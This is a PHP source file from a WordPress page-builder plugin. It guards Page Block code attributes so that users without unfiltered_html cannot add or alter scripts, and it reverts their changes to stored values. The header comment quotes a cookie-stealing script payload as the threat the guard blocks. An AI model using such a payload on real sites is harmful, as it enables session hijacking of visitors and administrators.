<?php
/**
 * Keeps section code (JavaScript, CSS, PHP) out of the hands of users who
 * may not publish unfiltered HTML.
 *
 * A Page Block's `js` and `css` attributes print as written. kses strips
 * tags from block attributes, not plain JavaScript, so without this an
 * Author could save `fetch('//x/?'+document.cookie)` into a section that
 * runs for every visitor and for every administrator who previews the page.
 *
 * The rule, applied on every post write (block editor, REST, classic editor,
 * autosaves, revisions and the frontend builder, which saves through
 * wp_update_post()): when the current user lacks `unfiltered_html`, each
 * Page Block's code attributes (js, css, phpExec, cssOutput, and non-default
 * jsLocation and output) must match what the previous version of the same
 * post already stored. Code an administrator wrote survives an Author's
 * edits; code the Author added or changed does not:
 *
 * 1. A block whose code attributes equal those of any Page Block in the
 *    stored post keeps them. Moving or duplicating a block keeps its code.
 * 2. Otherwise the block at the same position (counting Page Blocks in
 *    document order, nested ones included) gives back its stored code, so an
 *    edited script reverts instead of disappearing.
 * 3. With nothing stored at that position the code attributes are removed.
 *
 * Page Blocks stored inside a converted section's `content` attribute
 * (nativeContent) render too, so they are checked the same way.
 *
 * Library sections are not covered here: every library write path already
 * requires `manage_options`.
 *
 * @since 4.4.0
 */
if ( ! defined( 'ABSPATH' ) ) {
	exit;
}

final class GT_PB_Code_Guard {

	const BLOCK_NAMES = array( 'gt-page-block/page-block', 'marketers-delight/page-block' );

	/** Code attributes, with the value that means "unset". */
	const CODE_ATTRIBUTES = array(
		'js'         => '',
		'css'        => '',
		'phpExec'    => false,
		'cssOutput'  => '',
		'jsLocation' => 'footer',
		'output'     => 'inline',
	);

	public static function init(): void {
		// Late, after kses has run on the content.
		add_filter( 'wp_insert_post_data', array( __CLASS__, 'filter_post_data' ), 99, 2 );
	}

	/**
	 * wp_insert_post_data: apply the rule to the content being written.
	 *
	 * @param array $data    Slashed post data.
	 * @param array $postarr Raw post array.
	 * @return array
	 */
	public static function filter_post_data( $data, $postarr ) {
		if ( ! is_array( $data ) || ! isset( $data['post_content'] ) || current_user_can( 'unfiltered_html' ) ) {
			return $data;
		}
		$content = wp_unslash( (string) $data['post_content'] );
		if ( ! self::mentions_page_block( $content ) ) {
			return $data;
		}

		$guarded = self::guard(
			parse_blocks( $content ),
			parse_blocks( self::previous_content( $data, is_array( $postarr ) ? $postarr : array() ) ),
			'parse_blocks',
			'serialize_blocks'
		);
		if ( null !== $guarded ) {
			$data['post_content'] = wp_slash( serialize_blocks( $guarded ) );
		}
		return $data;
	}

	private static function mentions_page_block( string $content ): bool {
		foreach ( self::BLOCK_NAMES as $name ) {
			if ( str_contains( $content, 'wp:' . $name ) ) {
				return true;
			}
		}
		return false;
	}

	/**
	 * The stored content this write replaces: the post itself, or for a
	 * revision or autosave, its parent.
	 *
	 * @param array $data    Post data.
	 * @param array $postarr Raw post array.
	 */
	private static function previous_content( array $data, array $postarr ): string {
		$id = (int) ( $postarr['ID'] ?? 0 );
		if ( 'revision' === ( $data['post_type'] ?? '' ) && ! empty( $data['post_parent'] ) ) {
			$id = (int) $data['post_parent'];
		}
		$post = $id > 0 ? get_post( $id ) : null;
		return $post instanceof WP_Post ? (string) $post->post_content : '';
	}

	/**
	 * Apply the rule to parsed blocks.
	 *
	 * No WordPress calls of its own, so it is unit-tested on plain arrays.
	 *
	 * @param array         $blocks    Blocks being saved.
	 * @param array         $previous  Blocks stored before this save.
	 * @param callable|null $parse     parse_blocks(), to reach Page Blocks inside a converted section's content.
	 * @param callable|null $serialize serialize_blocks(), to write them back.
	 * @return array|null The changed blocks, or null when nothing changed.
	 */
	public static function guard( array $blocks, array $previous, ?callable $parse = null, ?callable $serialize = null ): ?array {
		$stored = array();
		self::collect( $previous, $stored, $parse );
		$index   = 0;
		$changed = false;
		$blocks  = self::walk( $blocks, $stored, $index, $changed, $parse, $serialize );
		return $changed ? $blocks : null;
	}

	/**
	 * Page Blocks inside a converted section's content, or null.
	 *
	 * @param array         $attrs Section attributes.
	 * @param callable|null $parse parse_blocks().
	 * @return array|null
	 */
	private static function native_blocks( array $attrs, ?callable $parse ): ?array {
		if ( ! $parse || empty( $attrs['nativeContent'] ) || ! is_string( $attrs['content'] ?? null ) ) {
			return null;
		}
		foreach ( self::BLOCK_NAMES as $name ) {
			if ( str_contains( $attrs['content'], 'wp:' . $name ) ) {
				$blocks = $parse( $attrs['content'] );
				return is_array( $blocks ) ? $blocks : null;
			}
		}
		return null;
	}

	/**
	 * Code attributes with a non-default value, in a fixed order.
	 *
	 * @param array $attrs Block attributes.
	 * @return array<string,mixed>
	 */
	public static function code_attributes( array $attrs ): array {
		$code = array();
		foreach ( self::CODE_ATTRIBUTES as $name => $default ) {
			if ( ! array_key_exists( $name, $attrs ) ) {
				continue;
			}
			$value = $attrs[ $name ];
			if ( is_bool( $default ) ? empty( $value ) : ( null === $value || $default === $value || '' === $value ) ) {
				continue;
			}
			$code[ $name ] = $value;
		}
		return $code;
	}

	private static function is_page_block( array $block ): bool {
		return isset( $block['blockName'] ) && in_array( $block['blockName'], self::BLOCK_NAMES, true );
	}

	/**
	 * Code attributes of every stored Page Block, in document order.
	 *
	 * @param array         $blocks Blocks.
	 * @param array         $stored Collected code attributes.
	 * @param callable|null $parse  parse_blocks().
	 */
	private static function collect( array $blocks, array &$stored, ?callable $parse ): void {
		foreach ( $blocks as $block ) {
			if ( ! is_array( $block ) ) {
				continue;
			}
			if ( self::is_page_block( $block ) ) {
				$attrs    = is_array( $block['attrs'] ?? null ) ? $block['attrs'] : array();
				$stored[] = self::code_attributes( $attrs );
				$native   = self::native_blocks( $attrs, $parse );
				if ( $native ) {
					self::collect( $native, $stored, $parse );
				}
			}
			if ( ! empty( $block['innerBlocks'] ) && is_array( $block['innerBlocks'] ) ) {
				self::collect( $block['innerBlocks'], $stored, $parse );
			}
		}
	}

	/**
	 * @param array         $blocks    Blocks.
	 * @param array         $stored    Stored code attributes, by position.
	 * @param int           $index     Position of the next Page Block.
	 * @param bool          $changed   Set when a block changed.
	 * @param callable|null $parse     parse_blocks().
	 * @param callable|null $serialize serialize_blocks().
	 * @return array
	 */
	private static function walk( array $blocks, array $stored, int &$index, bool &$changed, ?callable $parse = null, ?callable $serialize = null ): array {
		foreach ( $blocks as $key => $block ) {
			if ( ! is_array( $block ) ) {
				continue;
			}
			if ( self::is_page_block( $block ) ) {
				$attrs    = is_array( $block['attrs'] ?? null ) ? $block['attrs'] : array();
				$code     = self::code_attributes( $attrs );
				$position = $index++;
				if ( $code && ! in_array( $code, $stored, true ) ) {
					foreach ( array_keys( self::CODE_ATTRIBUTES ) as $name ) {
						unset( $attrs[ $name ] );
					}
					$attrs          = $attrs + ( $stored[ $position ] ?? array() );
					$block['attrs'] = $attrs;
					$blocks[ $key ] = $block;
					$changed        = true;
				}
				$native = $serialize ? self::native_blocks( $attrs, $parse ) : null;
				if ( $native ) {
					$inner_changed = false;
					$native        = self::walk( $native, $stored, $index, $inner_changed, $parse, $serialize );
					if ( $inner_changed ) {
						$blocks[ $key ]['attrs']['content'] = (string) $serialize( $native );
						$changed                            = true;
					}
				}
			}
			if ( ! empty( $block['innerBlocks'] ) && is_array( $block['innerBlocks'] ) ) {
				$blocks[ $key ]['innerBlocks'] = self::walk( $block['innerBlocks'], $stored, $index, $changed, $parse, $serialize );
			}
		}
		return $blocks;
	}
}

// Loaded by the plugin bootstrap; the unit tests load it without WordPress.
if ( function_exists( 'add_filter' ) ) {
	GT_PB_Code_Guard::init();
}
